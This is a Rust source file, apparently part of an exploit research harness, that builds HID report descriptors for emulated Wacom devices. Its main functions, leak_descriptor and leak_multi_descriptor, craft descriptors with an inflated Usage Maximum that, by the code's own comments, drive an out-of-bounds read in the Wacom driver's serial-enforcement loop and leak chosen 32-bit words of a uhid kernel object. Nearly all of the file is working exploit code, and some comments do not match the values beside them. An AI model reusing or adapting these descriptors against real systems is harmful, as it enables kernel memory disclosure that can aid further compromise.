//! HID report-descriptor construction for the research harness.
//! Written from the HID 1.11 item encoding and the public Wacom report usage
//! IDs; the byte stream is generated item by item, not copied from GPL code.

fn item(out: &mut Vec<u8>, base: u8, data: &[u8]) {
    // base carries bTag/bType but not the two low bSize bits. The HID
    // encoding uses 0,1,2,3 for 0,1,2,4 data bytes (not the byte count).
    let size_bits = match data.len() {
        0 => 0,
        1 => 1,
        2 => 2,
        4 => 3,
        _ => panic!("unsupported HID item length {}", data.len()),
    };
    out.push(base | size_bits);
    out.extend_from_slice(data);
}

fn usage_page(out: &mut Vec<u8>, page: u16) {
    if page <= 0xff {
        item(out, 0x04, &[page as u8]);
    } else {
        item(out, 0x04, &page.to_le_bytes());
    }
}

fn usage(out: &mut Vec<u8>, u: u16) {
    if u <= 0xff {
        item(out, 0x08, &[u as u8]);
    } else {
        item(out, 0x08, &u.to_le_bytes());
    }
}

fn usage_min(out: &mut Vec<u8>, u: u16) {
    if u <= 0xff {
        item(out, 0x18, &[u as u8]);
    } else {
        item(out, 0x18, &u.to_le_bytes());
    }
}

fn usage_max(out: &mut Vec<u8>, u: u16) {
    if u <= 0xff {
        item(out, 0x28, &[u as u8]);
    } else {
        item(out, 0x28, &u.to_le_bytes());
    }
}

fn collection(out: &mut Vec<u8>, kind: u8) {
    item(out, 0xa0, &[kind]);
}

fn end_collection(out: &mut Vec<u8>) {
    out.push(0xc0);
}

fn report_id(out: &mut Vec<u8>, id: u8) {
    item(out, 0x84, &[id]);
}

fn logical_min(out: &mut Vec<u8>, v: i32) {
    if (-128..=127).contains(&v) {
        item(out, 0x14, &[v as i8 as u8]);
    } else if (-32768..=32767).contains(&v) {
        item(out, 0x14, &(v as i16).to_le_bytes());
    } else {
        item(out, 0x14, &v.to_le_bytes());
    }
}

fn logical_max(out: &mut Vec<u8>, v: i32) {
    if (0..=255).contains(&v) {
        item(out, 0x24, &[v as u8]);
    } else if (0..=65535).contains(&v) {
        item(out, 0x24, &(v as u16).to_le_bytes());
    } else {
        item(out, 0x24, &(v as u32).to_le_bytes());
    }
}

fn report_size(out: &mut Vec<u8>, bits: u8) {
    item(out, 0x74, &[bits]);
}

fn report_count(out: &mut Vec<u8>, n: u8) {
    item(out, 0x94, &[n]);
}

fn input(out: &mut Vec<u8>, flags: u8) {
    item(out, 0x80, &[flags]);
}

/// Descriptor used by the 98499 serial-enforce OOB read.
///
/// It is a Digitizer/Pen application with report ID 1, an 8-bit InRange
/// field and a 32-bit ToolSerial field whose Usage Maximum is inflated to
/// `0x100 + index - 1`. The Wacom serial-enforcement loop then extracts
/// usage `j` from bit offset `32*j`, walking past the received report.
/// `index` selects which 32-bit word of the uhid object is read.
pub fn leak_descriptor(index: u16) -> Vec<u8> {
    assert!(index >= 1, "index starts at 1");
    let usage_max_value = 0x100u32 + index as u32 - 1;
    assert!(usage_max_value <= 0xffff, "usage maximum out of range");

    let mut d = Vec::new();
    usage_page(&mut d, 0x0d); // Digitizer
    usage(&mut d, 0x02); // Touch Pad? (application collection)
    collection(&mut d, 0x01);

    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x20);
    collection(&mut d, 0x00);

    report_id(&mut d, 0x01);

    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x32); // In Range
    logical_min(&mut d, 0);
    logical_max(&mut d, 1);
    report_size(&mut d, 8);
    report_count(&mut d, 1);
    input(&mut d, 0x02); // Data, Variable, Absolute

    usage_page(&mut d, 0x0d);
    usage_min(&mut d, 0x0100);
    usage_max(&mut d, usage_max_value as u16);
    usage(&mut d, 0x5b); // Tool Serial
    logical_min(&mut d, 0);
    logical_max(&mut d, 0x7fff_ffff);
    report_size(&mut d, 32);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    end_collection(&mut d);
    end_collection(&mut d);
    d
}

/// Multi-report variant of [`leak_descriptor`]: HID report ID `r`
/// (1-based) selects `indices[r-1]` as the OOB 32-bit offset, so a single
/// anchor can read several words from one fixed uhid object base.
pub fn leak_multi_descriptor(indices: &[u16]) -> Vec<u8> {
    assert!(!indices.is_empty(), "at least one index");
    assert!(indices.len() <= 64, "too many report ids for 4 KiB descriptor");
    let mut d = Vec::new();
    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x02);
    collection(&mut d, 0x01);
    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x20);
    collection(&mut d, 0x00);
    for (k, &index) in indices.iter().enumerate() {
        assert!(index >= 1, "index starts at 1");
        let usage_max_value = 0x100u32 + index as u32 - 1;
        assert!(usage_max_value <= 0xffff, "usage maximum out of range");
        report_id(&mut d, (k + 1) as u8);
        usage_page(&mut d, 0x0d);
        usage(&mut d, 0x32);
        logical_min(&mut d, 0);
        logical_max(&mut d, 1);
        report_size(&mut d, 8);
        report_count(&mut d, 1);
        input(&mut d, 0x02);
        usage_page(&mut d, 0x0d);
        usage_min(&mut d, 0x0100);
        usage_max(&mut d, usage_max_value as u16);
        usage(&mut d, 0x5b);
        logical_min(&mut d, 0);
        logical_max(&mut d, 0x7fff_ffff);
        report_size(&mut d, 32);
        report_count(&mut d, 1);
        input(&mut d, 0x02);
    }
    end_collection(&mut d);
    end_collection(&mut d);
    d
}

/// Bamboo Pad touch interface: report ID 16, 32-byte report. The
/// top-level Touch Pad application and Finger usage make the Wacom driver
/// classify this interface as a touch sibling.
pub fn bamboo_pad_descriptor() -> Vec<u8> {
    let mut d = Vec::new();
    usage_page(&mut d, 0x0d); // Digitizer
    usage(&mut d, 0x05); // Touch Pad
    collection(&mut d, 0x01);
    report_id(&mut d, 16);

    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x22); // Finger
    collection(&mut d, 0x00);

    usage(&mut d, 0x42); // Tip Switch
    logical_min(&mut d, 0);
    logical_max(&mut d, 1);
    report_size(&mut d, 1);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage(&mut d, 0x32); // In Range
    logical_min(&mut d, 0);
    logical_max(&mut d, 1);
    report_size(&mut d, 1);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage_page(&mut d, 0x01);
    usage(&mut d, 0x30); // X
    logical_min(&mut d, 0);
    logical_max(&mut d, 0x7fff);
    report_size(&mut d, 16);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage(&mut d, 0x31); // Y
    logical_min(&mut d, 0);
    logical_max(&mut d, 0x7fff);
    report_size(&mut d, 16);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    // Remaining 214 bits of the 31-byte report body (vendor-defined pad).
    usage_page(&mut d, 0xff00);
    usage(&mut d, 0x01);
    report_size(&mut d, 8);
    report_count(&mut d, 26);
    input(&mut d, 0x02);
    report_size(&mut d, 6);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    end_collection(&mut d); // physical
    end_collection(&mut d); // application
    d
}

/// Bamboo pen sibling: report ID 3, 8-byte report. The Pad reroutes its
/// 8-byte pen packet (report ID 3 + 7 bytes) to this interface.
pub fn bamboo_pen_descriptor() -> Vec<u8> {
    let mut d = Vec::new();
    usage_page(&mut d, 0x0d); // Digitizer
    usage(&mut d, 0x02); // Pen
    collection(&mut d, 0x01);
    report_id(&mut d, 3);

    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x20); // Stylus
    collection(&mut d, 0x00);

    usage(&mut d, 0x42); // Tip Switch
    logical_min(&mut d, 0);
    logical_max(&mut d, 1);
    report_size(&mut d, 1);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage(&mut d, 0x32); // In Range
    logical_min(&mut d, 0);
    logical_max(&mut d, 1);
    report_size(&mut d, 1);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage_page(&mut d, 0x01);
    usage(&mut d, 0x30); // X
    logical_min(&mut d, 0);
    logical_max(&mut d, 0x7fff);
    report_size(&mut d, 16);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage(&mut d, 0x31); // Y
    logical_min(&mut d, 0);
    logical_max(&mut d, 0x7fff);
    report_size(&mut d, 16);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    usage_page(&mut d, 0x0d);
    usage(&mut d, 0x30); // Tip Pressure
    logical_min(&mut d, 0);
    logical_max(&mut d, 0x7fff);
    report_size(&mut d, 16);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    report_size(&mut d, 6);
    report_count(&mut d, 1);
    input(&mut d, 0x02);

    end_collection(&mut d); // physical
    end_collection(&mut d); // application
    d
}

pub fn to_hex(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 3);
    for (i, b) in bytes.iter().enumerate() {
        if i != 0 {
            s.push(' ');
        }
        s.push_str(&format!("{b:02x}"));
    }
    s
}
